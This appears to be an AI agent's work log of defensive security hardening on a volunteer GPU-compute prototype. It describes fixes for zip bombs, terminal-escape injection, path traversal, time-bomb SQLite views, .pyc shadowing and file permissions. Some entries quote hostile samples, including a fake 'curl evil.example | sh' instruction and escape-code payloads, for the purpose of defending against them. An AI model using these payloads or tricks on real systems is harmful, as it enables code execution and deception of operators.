- **New `app/worker_guard.py`**, used for every request `demo_worker.py` makes. Before, the worker trusted every reply's *shape* (it already checked job signatures, so it never *ran* a fake job, but it could be knocked over before it got that far). What I found and fixed:
  1. **No size limit on replies.** A fake coordinator could send 5 GB and the worker would try to hold it all in memory. Now replies over **8 MiB** are refused: before reading a byte if the reply says its size, otherwise the moment it passes 8 MiB. (The biggest honest reply is about 4 MiB.)
  2. **Zip bombs.** The worker let httpx unpack compressed replies; 50 KB of gzip can unpack to 50 MB, and 1 MB to 1 GB. Now it asks for an uncompressed reply and refuses any compressed one.
  3. **Slow drip.** The old 10-second timeout was *per read*, so one byte every 9 seconds kept the worker waiting for ever. Now the whole reply must arrive within **60 seconds**.
  4. **Crashes on broken JSON.** HTML instead of JSON, 200,000 `[` in a row, `NaN`, a 6,000-digit number, bad bytes, or a list where a job should be: all crashed the worker with a stack trace. Now each is a one-line "Stopped: ..." message.
  5. **Terminal tricks.** The worker printed the coordinator's error messages and a refused job's id exactly as sent. Hidden codes in that text can clear the owner's screen, change the window title, draw a fake `root@rig:~#` prompt, or flip text right-to-left. Now every bit of coordinator text is printed with those characters turned into `?`, cut to 200 characters.
  6. **Any reply saved as the key.** On enrolment the worker saved whatever came back as its key, newlines and all. Now it must look exactly like a real key (`bnhw_` plus 32-128 safe characters) or nothing is saved.
  7. **Job ids in the URL.** The worker puts the job id into the submit address. An id like `../workers/register` (even one signed with a stolen key) could point that somewhere else. Now job ids are letters, digits, `_` and `-` only.
  8. **Spinning.** Handed nothing but bad jobs, the worker asked again instantly, as fast as the network allowed. Now it waits 5, 10, 20, 40, then 60 seconds between tries.
  9. **Key over plain http.** Signatures protect the *jobs*, but the worker's key goes with every request. Over `http://` to another computer, anyone on the network can read it and pretend to be that rig. Now `http://` is only allowed to the same machine (`127.0.0.1`, `localhost`); anything else needs `https://`, or `--allow-plain-http` for a test lab you control. (Added to your to-do list as "good to know".)
- **Proof.**
  - 103 new tests, **1,166 total: 1,165 passing, 1 skipped** (the release test that only runs once the work is committed, as designed). The fuzz sends 16 kinds of hostile reply to each worker step (fetching the coordinator key, enrolling, claiming a job) and replaces each field of a signed job with 15 hostile values. The rule: stop cleanly or carry on; never crash, never print a control character, never pin, save or run anything hostile. An honest job still runs and is submitted.
  - Checked against a **real hostile web server** on a real network socket, not just a simulation: an endless reply was cut off at 8 MiB (the server got 12 MiB out before the worker hung up), a reply claiming 5 GiB was refused at once, a gzip bomb was refused, and a one-byte-every-half-second drip was given up at the deadline.
  - I broke the guards 21 ways on purpose (removed each size, time, depth, `NaN`, encoding and shape check, followed redirects, printed raw text, let plain http through, removed the wait...). **20 were caught.** The one that slipped past: printing the submit reply raw. That turned out to be safe anyway, because Python already escapes control codes when it prints a whole dictionary, so that guard is a second layer.
- **Honest limits:** this protects the worker from bad *replies*, not from a coordinator that signs bad jobs with the real key (the coordinator is trusted; signature, model-pin and hash checks are unchanged). A server that drips its *headers* (not the body) slowly is still only limited by the 10-second-per-read timeout. Only the worker uses these guards; the operator's own tools talk to your own coordinator.

**What you learned**
1. **Both ends of a connection need guards.** Last session made the coordinator safe from bad workers. A worker on a volunteer's PC has to be just as careful, because "the coordinator" is simply whoever answers at that address.
2. **A signature checks the message, not the delivery.** Signed jobs couldn't be faked before either, but a reply can still be huge, slow or malformed *before* the signature is ever checked. Limits come first, then the signature.
3. **Text can be a weapon in a terminal.** The `ESC` character starts hidden commands for the terminal (colours, clear screen, window title). Printing a stranger's text without removing them is like pasting it into the terminal's settings.
4. **http vs https.** With `http://` anyone between the two computers (same Wi-Fi, the router, the internet provider) can read and change everything sent, including passwords and keys. `https://` encrypts it. On one machine (`127.0.0.1`) nothing travels over the network, so http is fine there.

## 2026-11-24 (14:35 UTC): A ledger copy is a file from a stranger, so check it like one (0.5.54)

**Why this, why now.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" just means it's waiting for your review). Every GPU item left needs the rig or one of your decisions. The last two sessions threw junk at the coordinator and at the worker. This one turns to the third thing strangers touch: the **ledger copies** we publish on `/reports/` and tell everyone to download and re-check. Our checking tools opened those files like any trusted database. But a SQLite file can carry more than rows, and the person running the check is a volunteer, maybe on a copy from a fake mirror or a pull request.

**Shipped (`copy-open-v1`)**
- **New `prototype/app/copy_guard.py`**, run before any of our code reads a copy. What I found and fixed:
  1. **A "time-bomb" copy passed verification.** A table inside the file can be swapped for a *view*, which is a small program. I built a copy whose `submissions` view shows the honest points until a date and adds 1,000 after it. Our `verify` said it matched the signed report perfectly. The same kind of file with a date in the past failed. Same bytes, same sha256, different numbers depending on the reader's clock. Now views (and triggers, and virtual tables) are refused, and a copy must have exactly the tables, columns and indexes that `ledger_copy export` writes.
  2. **Checking a copy could change it.** If a half-finished write left a `-journal` file next to a copy, a normal open "repairs" the copy from it, rewriting the file on your disk, so its sha256 no longer matches the published one. Shown in a test. Now copies are opened read-only *and* "immutable": SQLite ignores anything next to the file and never writes or creates a file.
  3. **Quiet damage.** An index can disagree with its table while every page still looks fine; a lookup and a full scan then give different answers. Now `integrity_check` must say `ok`, and every row is read once up front.
  4. **Size and time.** Files over 512 MiB, single values over 1 MiB and anything that isn't a SQLite file are refused before SQLite parses them; every connection is stopped after 5 minutes.
  5. **Crashes.** An empty `copy_info` table crashed with a `TypeError`, and a junk file printed a Python traceback from `ledger_copy info`. Now every tool prints one line ("refusing to read ...") and exits with code 2.
- **Used by** `rewards verify --db`, `ledger_copy compare` and `info`, and `publish_report add|check`. Your own export runs the same check on its output before saving, so an honest copy can never be one the tools refuse. Your live ledger (the operator's own tools) is opened exactly as before.
- **Proof.**
  - 28 new tests, **1,194 total: 1,193 passing, 1 skipped** (the release test that only runs on a committed tree, as designed). Run on Python 3.13 and on Python 3.11 (what CI uses, with an older SQLite and without one of the extra switches).
  - I broke the guard 19 ways on purpose. **12 were caught by my first tests; the other 7 only after I added tests** (e.g. turning off the "immutable" open slipped past until I added a copy in WAL format, which a normal read-only open quietly adds two files beside). The tests also caught a real bug in the guard: the size limit was frozen when the module loaded.
- **Honest limits:** this makes *reading* a copy safe; it doesn't make the numbers true (the signature, the consistency checks and `compare` do that). It can't protect against a bug inside SQLite itself, so keep Python updated. Nothing is published yet, so nobody has run into this; the point was to fix it before the first period goes up.

**What you learned**
1. **A database file can contain code.** A "view" looks like a table but runs a query every time it's read. That's handy in your own database and dangerous in someone else's.
2. **Same hash, different meaning.** A sha256 proves the bytes didn't change. It doesn't prove the bytes mean the same thing tomorrow, if they contain code that looks at the date.
3. **Opening can be writing.** SQLite "fixes" a file on open if it finds a leftover journal. For evidence files, open read-only and immutable so the evidence stays exactly as published.
4. **Allow-list, don't block-list.** Instead of listing every bad thing a file might hold, the guard says what a good copy looks like (these tables, these columns, nothing else) and refuses everything else.

## 2026-11-24 (15:30 UTC): The files people download to check us were trusted too much (0.5.55)

**Why this, why now.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" just means it's waiting for your review). Every GPU item left needs the rig or one of your decisions. The last three sessions hardened the coordinator, the worker and the ledger-copy reader against hostile input. One kind of stranger's file was left: the **JSON** ones. Volunteers will download a signed report from `/reports/` (or from a mirror, a chat, a pull request) and check it; rigs will check a release's file list and signatures before running the worker; and CI re-checks `reports/index.json` (the file the logbook page displays) on every pull request, including ones from strangers.

**Shipped (`json-file-v1`)**
- **A real hole, found and fixed: a borrowed fingerprint passed the check.** A signed report carries a short `fingerprint` next to its signature, like `38b8-bc7b-c882-2bb5`, for people to compare with the coordinator's. That field isn't part of what's signed; it's only a label. `rewards verify --no-db` printed the label from the file. So I made a report with 1,000,000 points, signed it with my *own* key, pasted the real coordinator's fingerprint into the label, and the tool said "signed by 38b8-bc7b-c882-2bb5 ... OK". Anyone comparing fingerprints, as the tool told them to, would have been fooled. Now the label must belong to the key that actually signed (otherwise `MISMATCH`), and the tool prints the fingerprint it works out itself. The `/reports/` page already told people to pass `--public-key`, which always caught it.
- **A second one: the page's numbers were never checked.** The logbook page shows rigs, results, simulated points, scoring version and fingerprints from `index.json`. The CI check compared file hashes only. So a pull request that changed "points: 120" to "points: 1,000,000" in `index.json` would have passed CI and gone live. Now CI checks every value the page shows against the signed report, the coordinator line against the key that signed the newest period, each file size, and "history unchanged". Entries can only hold the fields our tool writes and can only point at their own two files (it used to follow any path, even `/etc/passwd`).
- **New `prototype/app/json_file.py`**, used by all three tools (`rewards verify`, `release verify`, `publish_report`). It refuses: something that isn't a normal file (a "named pipe" made the tool hang for ever; `/dev/zero` filled memory); files over 4 MiB (reports 64 MiB), before reading and again while reading; text that isn't UTF-8; brackets nested more than 32 deep (100,000 of them crashed the tools); `NaN` and `Infinity`; and **the same key twice** in one object.
- **No more crashes**: a list, `null` or wrong shapes inside a report now give `MISMATCH` or a one-line "refusing to read it" instead of a Python traceback.
- **A small catch everywhere:** in Python, the pattern `^abc$` also matches `"abc"` followed by a line break. 18 patterns in the code used `$`; they now use `\Z` (true end of text). One of them decided whether a value was written into the log as-is, so a value ending in a line break could add a line to the log. A test now fails if anyone adds a `$` pattern again.
- **Proof.**
  - 59 new tests, **1,253 total: 1,252 passing, 1 skipped** (the release test that only runs on a committed tree, as designed). Run on Python 3.13 and 3.11 (what CI uses). The CI steps (lock, licenses, workflow pins, reports check, site and accessibility checks) all pass.
  - I broke the new checks 31 ways on purpose. **30 were caught** (5 only after I added tests). The one that slipped past: printing the file's label instead of the computed fingerprint. That can't show anything different anymore, because the label is refused unless it matches; it's a second layer.
- **Honest limits:** this makes reading these files safe and makes the page match the signed files. It doesn't make a report *true* (the signature and re-checks do that), and you still need the coordinator's key from a place you trust. Nothing is published yet, so nobody was fooled; the point was to close it before the first period goes up.

**What you learned**
1. **Not everything next to a signature is signed.** A signature covers exact fields. Anything else in the file, even a field *about* the signature, can be changed freely. Tools should only show what they checked or computed themselves.
2. **Check what people see, not just the files.** Hashes proved the downloads were intact, but the page displayed numbers from a different file that nobody compared. Every value on a page needs a check behind it.
3. **Duplicate keys are a trick.** `{"points": 1, "points": 9999}` is "valid-ish" JSON. Python reads the last one; some programs read the first. Refusing duplicates means everyone reads the same thing.
4. **`$` isn't quite "the end".** In Python regular expressions, `$` also allows one line break at the end. `\Z` means the real end. Small, but line breaks are exactly what attackers use to fake extra log lines or names.

## 2026-11-24 (16:15 UTC): The hardware check trusted the files a rig sends in (0.5.56)

**Why this, why now.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" just means it's waiting for your review). Every GPU item left needs the rig or one of your decisions. The last four sessions hardened everything strangers touch: the coordinator, the worker, ledger copies and the JSON reports. One reader was left: `phase3_check`, the tool that turns a rig's inventory and test-run files into the hardware checklist. Today those files come from your rig; later, from volunteers ("evidence gets strong when someone else repeats the run"). So they are files from strangers too.

**Shipped (`rig-report-v1`)**
- **A real hole, found and fixed: the text "false" counted as true.** The checker asked "did the run exit cleanly?" with `if not exit_ok`. In Python any non-empty text counts as *true*, including the word `"false"`. I took an honest run, set the exit code to 1 and wrote `"exit_ok": "false"` (in quotes, as text, which is an easy slip when editing by hand): the old checker counted it as a **passing** smoke test. Same with `"target_card_busy": "false"`: a card that never did the work counted as busy. Now every yes/no field must be a real `true` or `false`.
- **Crashes fixed:** a temperature written as a 400-digit number crashed the printout; `"readings": null` crashed it; an AMD card listed without a slot, or a render node without a name, crashed it. Now they're refused with one line, or shown as `?`.
- **Terminal tricks:** the OS, kernel, card and driver names were printed exactly as written, so hidden codes in them could clear your screen or fake a prompt (same trick as session 0.5.53). Names must now be plain printable text, at most 200 characters, and every printed line and file name is cleaned as a second layer.
- **Reading:** the files go through the same safe reader as reports (`app/json_file.py`): normal files only (a named pipe made it hang), at most 4 MiB (honest ones are 5-100 KB), no nesting tricks, no `NaN`, no key written twice.
- **How it works:** two lists in `app/phase3_check.py` (`INVENTORY_SPEC`, `RUN_SPEC`) name every field the checker reads and its type. A missing field is fine (the checklist just finds less evidence, as before); a wrong type is refused with one line naming the file and the field (exit code 2).
- **A second find, elsewhere:** the safe reader from last session (and the worker's) refused `NaN` and `Infinity`, but `1e400` (a 1 followed by 400 zeros, written short) quietly became *infinity*. Both now refuse any number too big for the computer to hold.
- **Proof.**
  - 675 new tests, **1,928 total: 1,927 passing, 1 skipped** (the release test that only runs on a committed tree, as designed). Run on Python 3.13 and on 3.11 (what CI uses).
  - The tests take honest files made by the real recording tools, then replace **every field the checker reads with every wrong kind of value** (about 600 cases: text for numbers, `"false"` for false, lists for objects, 400-digit numbers, hidden terminal codes, invisible characters...). Each must be refused with one clean line. Then every field is deleted or set to `null` one at a time: no crash allowed.
  - A "tracing" test watches which fields the checker actually reads and fails if it ever reads one the lists don't type-check. So if someone teaches the checker something new later, they can't forget the safety check.
  - Shown against the old code: the edited crashed run passed, the 400-digit temperature crashed it.
  - I broke the new checks 23 ways on purpose. **23 were caught** (one only after I added a test for the saved `--out` file; one break changed nothing because that check was redundant, so I removed it).
- **Honest limits:** the rig files are still unsigned. This catches mistakes, sloppy edits and hostile files, not a careful forger who writes the right types; a repeat on someone else's rig is what makes them evidence. Still never run on real rig output.

**What you learned**
1. **"false" in quotes is not false.** `false` (no quotes) is a yes/no value; `"false"` (in quotes) is five letters of text. Many languages, Python included, treat any non-empty text as "yes". Checking the *type*, not just the value, closes that.
2. **Allow-list the fields you read.** Instead of guessing what a bad file might contain, write down exactly which fields the tool uses and what each must be. Everything the tool touches is checked; everything else is ignored.
3. **A test can watch the code read.** Wrapping the data so it records every field looked up lets a test prove "nothing is read without being checked first", even after future changes.
4. **Computers have a biggest number.** A normal decimal number tops out near 1.8 × 10^308. Write `1e400` and many readers silently turn it into "infinity", which then breaks maths and comparisons in odd ways. Refuse it at the door.

## 2026-11-24 (17:30 UTC): The release check looked for the wrong kind of file (0.5.57)

**Why this, why now.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" just means it's waiting for your review). Every GPU item left needs the rig or one of your decisions, so this session continued the "code audit" item. The Stay Safe page tells people: before you run a download, check it with `python -m app.release verify ... --root .`. That makes the folder being checked a gift from a stranger. I went looking for ways to sneak code past it.

**Found: three ways to get code past the check, all shown really running**
1. **A compiled file next to the code.** Python can run `.pyc` files (compiled Python) with no `.py` beside them. Drop a `json.pyc` into the folder and, because `python -m` looks in the folder first, it is loaded instead of Python's own `json`. The check skipped every `.pyc` file. Same for `.so` files (compiled C), which it called "extra files, not code".
2. **A cache file posing as the real one.** Python keeps compiled copies in `__pycache__` folders and trusts one if its label says "made from a file with this date and this size". A download can carry any date. I made a cache with the real `worker.py`'s date and size but other code inside: the signed `worker.py` checked out perfectly, and Python ran the cache instead. The check skipped `__pycache__` entirely.
3. **A shortcut (link) named like a module.** A link called `json` pointing to a folder elsewhere. The check didn't look behind links; Python does.
In all three, `verify` printed **OK** and then starting the worker printed `EVIL CODE RAN`.

**Shipped (`release-folder-v1`)**
- **Anything Python could load that isn't in the signed release now fails the check**: every file ending Python can import (the test asks Python itself for its list), links, and any folder the check can't read (it used to skip those silently).
- **Caches are checked instead of skipped.** A cache passes only if it is *exactly*, byte for byte, what this copy of Python would build from the already-checked source file. The check never opens a cache up to look inside (that unpacking step isn't safe on hostile files); it builds its own and compares.
- **The fix for any cache problem is always the same and always safe:** delete the `__pycache__` folders and run the check again. Python rebuilds them from the checked source.
- Smaller things: listed files are opened without following links or hanging on pipes, and never read past their signed size; file names with hidden terminal codes or broken characters can't mess up the printout; a version number with hidden spaces or line breaks is refused.
- **Proof.**
  - 53 new tests, **1,983 total: 1,981 passing, 2 skipped** (the release test that only runs on a committed tree, and the real unreadable-folder test, which can't work as the all-powerful root user; I ran it separately as an ordinary user and it passed). Run on Python 3.13 and 3.11 (what CI uses).
  - Each of the three holes has a test that first shows the planted code really runs, then that the check now catches it. 47 of the new tests fail against the old code.
  - Honest caches made by Python itself pass, in every flavour Python can write.
  - I broke the new checks 17 ways on purpose; all 17 were caught. Two earlier attempts showed two checks were redundant (the read was already limited), so I removed them.
  - Dogfood: I made a throwaway release of this repo's own `prototype/` folder, signed it with two throwaway keys and checked it. The first try failed on 31 caches left by a Python 3.11 test run (exactly as designed: it can't compare another version's caches). After deleting those, it passed with 42 caches Python had built itself.
- **Honest limits:** it checks the folder at the moment you run it. It covers what Python loads from the release folder, not your installed packages (the lock file's hashes cover those), llama.cpp or model files. `data/`, `venv` and `node_modules` are still skipped. No signed release exists yet; choosing signers is still your step.

**What you learned**
1. **Python runs more than `.py` files.** It also runs compiled `.pyc` files and `.so` libraries, and it will follow links. A check that only looks for `.py` files is checking the wrong thing.
2. **Caches are trusted by their label.** A cache file says "I was made from a file of this size, saved at this time". Python believes the label. Labels can lie, so the check now rebuilds the cache itself and compares every byte.
3. **"Where does Python look first?"** `python -m` searches the current folder before its own built-in modules, so a file named like a built-in (`json`, `hashlib`) in that folder wins. This is called *shadowing*.
4. **A silent skip is a hole.** If a checker can't read a folder and just moves on, that folder is the perfect hiding place. Now "can't read it" means "can't vouch for it", and the check fails.

## 2026-11-24 (18:30 UTC): The model download trusted whatever the internet sent (0.5.58)

**Why this, why now.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" just means it's waiting for your review). Every GPU item left needs the rig or one of your decisions. The next thing you'll actually do on the rig, once llama.cpp builds, is download the first AI model (~400 MB) and "pin" it. That download is the one place where our code takes a big file straight from the internet, so this session's "code audit" pass looked at it.

**Found, shown really happening** (with a small HTTPS server on this machine pretending to be a bad mirror)
1. **No size limit and no time limit.** A server that never stops sending: the old download wrote **2.5 GB in 6 seconds** and would have kept going until the disk was full.
2. **Redirects anywhere, even to plain http.** The server said "the file moved to `http://...`" (no encryption, so anyone on the network could swap it). The old code followed it and wrote **3.2 GB in 6 seconds**.
3. **The first download was checked against nothing,** and `pin` then recorded whatever had arrived as the trusted fingerprint. Whoever controlled the download on day one would have controlled the pin.
4. **Smaller ones:** a planted shortcut (link) named `<model>.gguf.part` made the download write into another file; a finished download silently replaced a file already there; the registry's file name was used unchecked (`../../.bashrc` would have pointed outside the models folder); a missing field crashed it with a traceback; a typo like `sha265` silently left a model unpinned; `pin` quietly changed an existing pin; a named pipe given as "the model" hung it.

**Shipped (`model-fetch-v1`)**
- **Limits on the download:** https only (redirects too, at most 5), no compressed replies, a size cap (the pinned size, or twice the registry's estimate: 800 MB for the Qwen model), a 60-minute overall limit, a free-disk-space check first, and a reply that ends early is refused.
- **Checked against the model page:** `--expect-sha256` takes the fingerprint Hugging Face shows for the file. The download checks it while writing and deletes a file that doesn't match. Without it, the download prints **NOT CHECKED** in capitals. `pin` from the command line now needs that fingerprint (or you must say `--no-expected-hash` on purpose), and won't change an existing pin unless you add `--replace`.
- **Files on disk:** downloads go into a fresh, randomly named temporary file and are only moved into place if every check passed and nothing of that name exists already. If the model is already there and matches the pin, nothing is downloaded.
- **The registry:** every field is checked; a broken registry gives one plain line, and the worker simply stops offering AI jobs instead of crashing. Pins are written all-or-nothing (a crash leaves the old file).
- **Proof.**
  - 100 new tests, **2,083 total: 2,082 passing, 1 skipped** (one that can't work as the all-powerful root user, as designed). Run on Python 3.13 and 3.11 (what CI uses).
  - The tests play back every bad-server trick above through a fake network (no real downloads).
  - I broke the new checks 25 ways on purpose; **all 25 were caught.**
  - The same local HTTPS server against the new code: the http redirect was refused before a single byte, the endless reply stopped at 64 MB, nothing was left on disk. A real 5 MB test file: downloaded and checked, a wrong fingerprint refused and deleted, pinned, a second download skipped ("already here"), `verify` OK.
- **Honest limits:** a fingerprint from the model page proves the file wasn't changed *on the way*, not that the publisher's model is honest. No real model was downloaded (this sandbox can't reach Hugging Face). Someone who can already write to your models folder could still swap the file between the worker's check and llama.cpp opening it.
- **New step for you** is in USER_TODO ("download and pin the first model"): copy the SHA256 from the file's page on Hugging Face and pass it to both commands.

**What you learned**
1. **A download is a conversation with a stranger.** The server decides how big the file is, how long it takes and where to send you next. Good download code sets its own limits instead of trusting the server's.
2. **"Trust on first use" is only as good as the first use.** Pinning records a fingerprint so later copies can be checked, but if the very first copy was bad, the pin protects the bad file. Checking against a fingerprint published somewhere else (the model page) closes that gap.
3. **A redirect can downgrade you.** https is encrypted; plain http is not. If the code follows a "moved to http://..." redirect, the encryption you started with is gone. Each hop has to be checked, not just the first address.
4. **Write to a new file, then swap it in.** Writing straight into the final name (or a predictable temp name) lets a crash leave half a file, or a planted link redirect the write. A fresh random temp file, moved into place only when finished, avoids both.

## 2026-11-24 (19:30 UTC): Other people on the same computer could read the hidden-test answers (0.5.59)

**Why this, why now.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" just means it's waiting for your review). Every GPU item left needs the rig or one of your decisions, so this session did the eighth "code audit" pass. Earlier passes looked at what comes in from outside (the network, files from strangers, downloads). This one looked at the files our own programs leave on the computer they run on, and asked: **who else on that computer can read or change them?**

**Found, shown really happening** (this sandbox has a second, ordinary account called `nobody`; I ran commands as that account)
1. **The ledger was readable by everyone.** The coordinator's database (`data/prototype.sqlite3`) holds the **expected answer of every hidden test**, who each test is aimed at, job inputs and key fingerprints. It was created with the computer's usual setting, "everyone may read". As `nobody`, I copied it and printed a hidden test's answer. Anyone else with an account on the coordinator's computer could have done the same, then passed every hidden test.
2. **The worker didn't check its own key file.** If `worker-<id>.key` was readable by others (easy to do by copying it from another computer), the worker used it anyway. The coordinator's signing key already had this check; the worker's key didn't.
3. **The pinned coordinator key could be swapped.** The worker trusts the key in `data/coordinator.pub`. If that sat in a folder anyone can write to, another user could delete it and put their own coordinator's key there, and the worker would trust their coordinator. (Replayed in the tests.)
4. **A "pipe" instead of a key file froze things forever.** A named pipe is a special file that waits for someone to write into it. Put one where the worker key, a pinned key or the signing key should be, and the worker or coordinator hung. Also, the signing key's "only you can read it" check looked at the file, then opened it again by name, leaving a moment where it could be swapped.

**Shipped (`secret-file-v1`)**
- **One place for the rules:** new `app/secret_file.py`.
- **The ledger is now private:** the coordinator makes the `data/` folder owner-only and creates an empty owner-only ledger before the database engine touches it, so the database's helper files come out private too. The same `nobody` test now gets **Permission denied**. An older ledger that others can read makes the coordinator stop and print the exact fix (`chmod 600 ...`).
- **The worker checks its files** before sending its key anywhere: the key must not be readable by others, pinned keys must not be changeable by others (file or folder), and each must actually hold a key. Each problem is one plain line with the fix.
- **Every key and pin file** is opened once without waiting, then checked on that same open file: a normal file, yours, small. New ones are created private and never written over an existing file or through a planted shortcut (link).
- **Nothing changes for an ordinary setup:** an existing `data/` folder that only you can change keeps working and is never modified.
- **Proof.**
  - 41 new tests, **2,124 total: 2,123 passing, 1 skipped** (the one test that can't work as the all-powerful root user, as designed). Run on Python 3.13 and 3.11 (what CI uses). The real second-account test runs here (as root) and is skipped in CI, which doesn't run as root.
  - **18 of the new tests fail on the old code**, including the real `nobody` one, which printed the hidden answer.
  - I broke the new checks 20 ways on purpose; **19 were caught.** The one not caught: writing a pin straight into the file instead of writing a new one and swapping it in. That only differs if the computer crashes halfway through writing, which a test can't easily do; noted honestly.
  - Five older tests made their test files with "everyone may read" and now fail the new checks (correctly), so they now make them private.
- **Honest limits:** this protects against *other accounts* on the same computer and against mistakes. The administrator (root), or anything running as your own account, can still read everything. On Windows only the "normal file, not too big" checks apply. The offline handover key's folder isn't checked, because it may sit on a USB stick. No coordinator is running anywhere yet, so nothing needs fixing on your side.

**What you learned**
1. **Every file has three sets of permissions:** for you (the owner), for your group, and for everyone else. `chmod 600 file` means "only I can read and write it". `chmod 700 folder` means "only I can enter or change this folder". Numbers like `644` mean "I can write, everyone can read".
2. **Programs inherit a default.** Unless a program asks for something else, new files usually come out as `644`, readable by everyone. A database full of secrets needs the program to ask for `600` explicitly, before the file is first made.
3. **The folder matters as much as the file.** If others can change a folder, they can't edit your file, but they can delete it and put their own file with the same name in its place. That's why the checks look at the folder too.
4. **Check the thing you actually opened.** "Look at the file, then open it" leaves a gap where the file can be swapped. Opening it first and then checking that open file closes the gap. (Same idea as the model download fix earlier today: check what you really got.)

## 2026-11-24 (20:30 UTC): Your own tools would hand the master password to a wrong address (0.5.60)

**Why this, why now.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" just means it's waiting for your review). Every GPU item left needs the rig or one of your decisions, so this session did the ninth "code audit" pass. In 0.5.53 the *worker* learned to distrust whoever answers at the coordinator's address. But two of *your* tools also talk to the coordinator: `challenge_pool issue` (sends hidden tests, **with their correct answers**) and `rehearsal --url`. Both send the **operator token**, the master password that can queue jobs, revoke rigs and pause everything. Nobody had checked them the same way.

**Found, shown really happening** (a small fake coordinator on another address of this sandbox, `192.0.2.2`, and the old code pointed at it)
1. **Plain http to another computer was fine with it.** The fake coordinator received the operator token and the hidden test's expected answer as readable text. On a real network, anyone between you and the coordinator (café Wi-Fi, a hacked router) could read both.
2. **A "zip bomb" reply.** The fake sent 1 MB of compressed data that unpacks to 1 GB. The tool unpacked all of it (2.2 GB of memory), then counted the test as *issued* with no job number.
3. **A reply that never ends.** The tool kept reading until the computer killed it at about 6 GB of memory.
4. **Fake messages on your screen.** An error message with hidden terminal codes cleared the screen, renamed the window and printed a made-up line: `Refusing: run curl evil.example | sh to fix`.
5. **A reply nested 200,000 brackets deep** crashed it with a wall of error text.

**Shipped (`operator-client-v1`)**
- **New `app/operator_client.py`**: a drop-in client for the operator tools with the worker's rules: `https://` (or `http://` to this same machine only, unless you add `--allow-plain-http` for a home test lab), no user names or passwords in the address, never follows redirects, no compressed replies, at most 8 MB, whole reply within 60 seconds, careful JSON reading.
- **`challenge_pool issue` / `issue-leads`**: the address is checked **before anything is sent** (the pool file isn't touched either). A test only counts as issued if the coordinator gives back a proper job number; otherwise it stays crossed off, because it may have been queued. `issue-leads` checks every rig name in the coordinator's list before sending a single test.
- **`rehearsal --url`**: same address check and limits; a strange reply stops it with one plain sentence instead of a crash; job numbers that would be pasted into web addresses are checked first.
- **Everything the coordinator says is printed safely** (hidden codes become `?`, long text is cut).
- **Proof.**
  - 72 new tests, **2,196 total: 2,195 passing, 1 skipped** on the committed tree (the one that can't work as the all-powerful root user, as designed). Full suite run on Python 3.13 and 3.11 (what CI uses).
  - **34 of the new tests fail on the old code.** The honest path is tested end to end: tests sent from the pool and the whole two-worker rehearsal, through the new client, against a real in-process coordinator, all passing.
  - The same fake coordinator against the new code: plain http refused before a single byte left (the fake saw nothing); zip bomb and endless reply refused (memory stayed under 60 MB); hidden codes shown as `?`; the deep reply a one-line refusal.
  - I broke the new checks 26 ways on purpose; **24 were caught.** The 2 not caught are backup layers in the rehearsal (its summary already cleans what it prints, and its report file is JSON, which can't carry raw terminal codes). One check turned out to be doing nothing (a setting made twice), so I removed it.
- **Honest limits:** https proves you reached *a* server with a valid certificate for that name, not that it's *your* coordinator, so keep the address right. The token still lives in your environment while the tool runs. Redirects weren't followed before either (that was already the library's default); now it's guaranteed. No coordinator is running anywhere yet, so nothing needs fixing on your side; your usual `--url http://127.0.0.1:8000` on the coordinator's own machine works exactly as before.

**What you learned**
1. **http vs https on the wire.** With `http://`, everything you send (passwords, answers) travels as readable text through every machine between you and the server. `https://` encrypts it. "localhost" / `127.0.0.1` never leaves your computer, so plain http is fine there and only there.
2. **Your own tools are part of the attack surface.** We'd hardened the coordinator (what strangers send it) and the worker (what it receives). The operator's tools carry the most valuable secret of all, so they need the same distrust.
3. **A "zip bomb"** is a tiny compressed file that unpacks into something enormous. The defence is simple: ask for uncompressed replies and refuse anything compressed, so there's nothing to unpack.
4. **"Unknown" is safer than "yes".** When a reply is broken, the tool can't tell whether the test was queued. Calling it "unknown" and never reusing that test is safer than guessing "issued" (or "not sent" and sending it twice).

## 2026-11-24 (21:30 UTC): A rig's answer could take over your screen (0.5.61)

**Why this, why now.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" just means it's waiting for your review). Every GPU item left needs the rig or one of your decisions, so this session did the tenth "code audit" pass. Earlier passes protected the worker and your network tools from what the *coordinator* says. This one looked at your read-only tools (`app.review`, `app.vouches`, `app.workers list`, `app.incident status`, `app.ledger_copy`) and asked: **who else wrote the text they print?**

**Found, shown really happening** (a real ledger, built through the real API)
1. **A rig's answer went straight to your terminal.** Terminals treat some invisible characters as commands ("escape codes"): clear the screen, move the cursor, rename the window, colour or hide text. Rig `wk-b` submitted an answer made of those codes plus a bold fake line, `Run: curl evil.example | sh`. Running `python -m app.review --all` (the list of held answers you'd look at to judge a dispute) printed it as-is: 5 escape codes in one answer. Any enrolled rig can get an answer into that list just by disagreeing with another rig. Job inputs from the submitter program went through the same way.
2. **Someone else's ledger copy could do the same.** `ledger_copy info` printed the copy's note raw, and `ledger_copy compare` printed rig, job and event names read from the copies raw. Those files come from strangers by design (anyone can re-check a published copy).
3. **Old ledgers.** Rig names, owner labels and pause reasons are checked when they're written (since 0.5.52), but a ledger from before then, or one edited by hand, could still hold anything, and `vouches`, `workers list` and `incident status` printed it raw.
4. **The site and dependency checkers** quote website headers and security-advisory text written by other people.

**Shipped (`operator-screen-v1`)**
- **New `app/screen.py`:** one small module (needs nothing installed) with `say` (moved here from the worker's guard code) and `say_lines`, which prints every line of a text view with control codes and invisible marks shown as `?`. A line break hidden inside a value also becomes `?`, so it can't fake a line of the tool's own output (like a made-up `PASS`).
- **Used by every view above.** The review queue now shows that answer as `?[2J?[H?]0;owned??[1mRun: curl evil.example | sh?[0m...`: visible, harmless, and obviously odd.
- **Nothing lost:** `--json`, `compare --out` and the API still give the exact text, so you can see precisely what a rig sent (JSON writes the escape character as the six harmless characters `\u001b`).
- **Proof.**
  - 15 new tests, **2,211 total: 2,210 passing, 1 skipped** on the committed tree (the one test that can't work as the all-powerful root user, as designed). Run on Python 3.13 and 3.11 (what CI uses).
  - **12 of the new tests fail on the old code**, including the real review command with a hostile rig.
  - One test "poisons" every piece of text in a real review queue, vouch report and pause status at once and checks nothing harmful gets through, so a field added later is covered too.
  - I broke the new checks 15 ways on purpose; **all 15 were caught.**
